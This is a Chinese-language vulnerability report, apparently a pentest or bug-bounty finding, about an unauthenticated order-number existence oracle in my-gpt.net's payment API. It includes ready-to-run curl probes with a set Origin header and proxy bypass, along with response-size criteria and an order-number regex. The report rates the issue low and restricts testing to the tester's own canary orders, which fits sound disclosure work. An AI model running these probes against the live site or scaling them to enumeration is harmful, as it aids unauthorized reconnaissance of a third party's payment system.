# my-gpt.net /api/payments/{orderNo}/restart-check 与 /resubmit：零鉴权订单号存在性 oracle

## 0. 一句话结论

同端点、同请求体、唯一变量是 URL 里的 `orderNo`：

- **真实存在的订单号**（任意状态，只要在库）→ 订单被推进到凭证校验层，返回 **HTTP 403 / 114B** `{"error":{"code":"ORDER_ACCESS_INVALID","message":"请使用原下单浏览器核对付款，或联系客服。"}}`
- **格式合法但库中不存在** → **HTTP 404 / 88B** `{"error":{"code":"ORDER_NOT_FOUND","message":"未找到订单，请检查订单号。"}}`

状态码、错误码、响应字节长度三重可分，且 `/resubmit` 同构。无需任何账号、Cookie、Turnstile token，构成匿名订单号存在性 oracle。

## 1. 前置条件

1. 一个格式合法的 `orderNo`：`^MG\d{8}[A-Z0-9]{8}$`（MG + 8 位日期 + 8 位大写字母数字）。真实单号可用我方自建 canary 订单（任意状态均可，EXPIRED 也行）。
2. 请求头 `Origin: https://my-gpt.net`（服务端硬校验，客户端可自设）。
3. 必须直连：`curl --noproxy '*'`，python 用 `requests(trust_env=False)` / `urllib` 清空代理变量。平台代理对本站恒 `CONNECT 502`，走代理会全阴性。
4. 无需账号、Cookie、Authorization、Turnstile token。
5. 串行发送，间隔 ≥1.5–2s，不做批量枚举（见 §6 边界）。

## 2. 请求模板（三发定型）

```bash
H=https://my-gpt.net
J='Content-Type: application/json'
O="Origin: $H"

# ① 真实单 + 错误 lookupCode → 403 / 114B（主判据：该单号存在）
curl -sS --noproxy '*' -D - -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "$H/api/payments/MG20261112XXXXXXXX/restart-check" \
  -H "$J" -H "$O" \
  --data '{"lookupCode":"AAAAAAAAAAAA","allowClose":false}'
# 期望：
# HTTP/2 403
# {"error":{"code":"ORDER_ACCESS_INVALID","message":"请使用原下单浏览器核对付款，或联系客服。"}}
# [403 114B]

# ② 格式合法但虚构的单号 + 同一错误码 → 404 / 88B（判据：该单号不存在）
curl -sS --noproxy '*' -D - -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "$H/api/payments/MG2026111100000000/restart-check" \
  -H "$J" -H "$O" \
  --data '{"lookupCode":"AAAAAAAAAAAA","allowClose":false}'
# 期望：
# HTTP/2 404
# {"error":{"code":"ORDER_NOT_FOUND","message":"未找到订单，请检查订单号。"}}
# [404 88B]

# ③ /resubmit 同构验证（证明不是单点实现瑕疵）
curl -sS --noproxy '*' -D - -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "$H/api/payments/MG20261112XXXXXXXX/resubmit" \
  -H "$J" -H "$O" \
  --data '{"lookupCode":"AAAAAAAAAAAA","fullSessionJson":"{\"user\":{\"email\":\"canary@example.com\"},\"accessToken\":\"x\"}"}'
# 真实单 → 403/114B ORDER_ACCESS_INVALID；虚构单 → 404/88B ORDER_NOT_FOUND
```

**必须做 A/B**：两次请求的 `lookupCode` 必须是同一个错误值（如 `AAAAAAAAAAAA`），唯一变量只允许是 `orderNo` 是否真实存在，否则无法归因。

## 3. 判据

| 输入 | HTTP | Content-Length | error.code |
|---|---|---|---|
| 真实订单号 + 错误凭证 | 403 | 114B | ORDER_ACCESS_INVALID |
| 伪造订单号（格式合法）+ 同一错误凭证 | 404 | 88B | ORDER_NOT_FOUND |

- 连续 3 轮交替复现（403/114B ×3、404/88B ×3，时延均 ~0.7s）即定性成立。
- **正确凭证基线（可选，用于证明 403 不是兜底）**：对自有真实单传正确 `lookupCode` → `200`，返回 `{"canReorder":true/false,"state":"READY|CHECKING",...}`，说明 403 = 订单存在但凭证/浏览器不符。
- **阴性对照（证明 oracle 只在这两个端点）**：
  - `POST /api/payments/{orderNo}/prepare`：真实单与伪单一律 `404 / 92B ORDER_CREDENTIALS_INVALID`（同形，无差分）。
  - `POST /api/payments/{orderNo}/reconcile`：同上，一律 `404 / 92B`。
  - `POST /api/sms/orders/lookup`：真实单与伪单均 `404 / 147B ORDER_ACCESS_INVALID`（同形）。
  - `POST /api/orders/lookup`：真实单与伪单均 `404 / 118B ORDER_NOT_FOUND`（同形）。

## 4. 危害与利用方式

- 未认证方可用一枚已知/猜测的单号确认其**是否真实存在**，为后续针对该单的 `prepare` / `reconcile` / `resubmit` 定点尝试提供筛选门。
- 不返回订单内容、金额、状态、买家信息；不能跨单读取。
- 单号码空间：`MG + 8 位日期 + 8 位 36 进制 ≈ 2.8×10^12`，且 `resubmit` 有效频控（实测第 4 发即 `429 / 85B RATE_LIMITED`；另一轮 39 发未见 429，频控口径不稳定），单独枚举不可行。
- 结论：**low**，属于信息暴露/存在性判定，不是订单读取或资金面漏洞。

## 5. 失败时的常见原因

1. **走了平台/本机代理** → `CONNECT 502`、TLS 断连或响应改写；必须 `--noproxy '*'` / `trust_env=False`。
2. **没带 `Origin: https://my-gpt.net`** → 可能被边缘层拦成 403/其它形态，误判为 `ORDER_ACCESS_INVALID`；必须看 `error.code` 与字节长度双判据，不要只看状态码。
3. **`orderNo` 格式不合法**（位数不对、含小写/横线）→ 可能返回 400 参数错误，与 oracle 无关；先用正则校验。
4. **HTTP/2 下 curl 未带 `-D -` 看不到 Content-Length** → 用 `-w '%{size_download}'` 或 python 读 `len(body)`，字节数本身就是判据之一。
5. **拿真实单但用了正确 `lookupCode`** → 返回 200，属于基线不是 oracle 阳性。
6. **把 `/prepare`、`/reconcile`、`/api/orders/lookup` 的响应当作 oracle** → 这些端点已合并错误语义，真实/伪单完全同形，必须用 `restart-check` 或 `resubmit`。

## 6. 边界与证伪

- **证伪条件**：对任意随机格式合法单号重复测试均出现 403/114B（而非 404/88B），或同一单号两次结果不一致 ⇒ 本判断不成立。已用多轮交替排除。
- 频控：`resubmit` 曾实测第 4 发 429/85B `RATE_LIMITED`，另一轮 39 发未见 429；说明限流口径与出口/路径有关，不要依赖「无限速」做批量枚举。
- 该 oracle 只回答「这个单号是否存在」，不构成订单数据读取，也不改变任何订单状态（探针 `lookupCode` 全为错误值，`allowClose:false`）。